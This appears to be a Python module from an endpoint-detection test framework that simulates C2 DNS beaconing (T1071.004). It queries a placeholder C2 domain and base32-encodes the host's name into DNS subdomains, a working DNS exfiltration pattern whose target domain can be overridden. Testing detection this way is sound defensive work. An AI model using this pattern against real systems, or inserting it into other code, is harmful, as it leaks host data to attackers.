import socket
import time
import base64
from typing import Optional, List

from modules.base_module import BaseModule, ModuleResult, TechniqueResult

# Harmless DNS lookups to simulate C2 DNS beaconing
SIM_DOMAINS = [
    "time.cloudflare.com",
    "ntp.ubuntu.com",
    "pool.ntp.org",
]

SIM_C2_DOMAIN = "sim-c2.edr-test.local"


class DNSBeacon(BaseModule):
    name = "dns_beacon"
    description = "Simulate C2 DNS beaconing behavior (T1071.004)"
    technique_id = "T1071.004"
    tactic = "Command and Control"
    requires_root = False

    def run(self, target: Optional[str] = None, **kwargs) -> ModuleResult:
        self._start_timer()
        beacon_count: int = int(self.config.get("beacon_count", 3))
        beacon_interval: float = float(self.config.get("beacon_interval", 1.0))
        domain: str = kwargs.get("domain", SIM_C2_DOMAIN)

        beacons: List[dict] = []
        for i in range(beacon_count):
            result = self._send_beacon(domain, i)
            beacons.append(result)
            if i < beacon_count - 1:
                time.sleep(beacon_interval)

        # Also simulate encoding data in DNS subdomain (common C2 pattern)
        encoded_beacons = self._simulate_data_exfil_dns(domain)

        success_count = sum(1 for b in beacons if b.get("resolved") or b.get("attempted"))
        return self._make_result(
            TechniqueResult.SUCCESS,
            f"Sent {beacon_count} simulated DNS beacons to {domain}",
            artifacts={
                "domain": domain,
                "beacons": beacons,
                "encoded_dns_queries": encoded_beacons,
            },
        )

    def _send_beacon(self, domain: str, seq: int) -> dict:
        subdomain = f"beacon-{seq}.{domain}"
        result = {"sequence": seq, "query": subdomain, "resolved": False, "attempted": True}
        try:
            socket.getaddrinfo(subdomain, None)
            result["resolved"] = True
        except socket.gaierror:
            pass  # Expected for sim domain
        return result

    def _simulate_data_exfil_dns(self, base_domain: str) -> List[str]:
        # Simulate encoding host info in DNS label (attacker C2 pattern)
        data = socket.gethostname()[:32]
        encoded = base64.b32encode(data.encode()).decode().lower().rstrip("=")
        chunks = [encoded[i:i+32] for i in range(0, len(encoded), 32)]
        queries = [f"{chunk}.{base_domain}" for chunk in chunks]
        # Just construct the queries, don't resolve - enough to trigger DNS-based EDR
        for q in queries:
            try:
                socket.getaddrinfo(q, None)
            except socket.gaierror:
                pass
        return queries
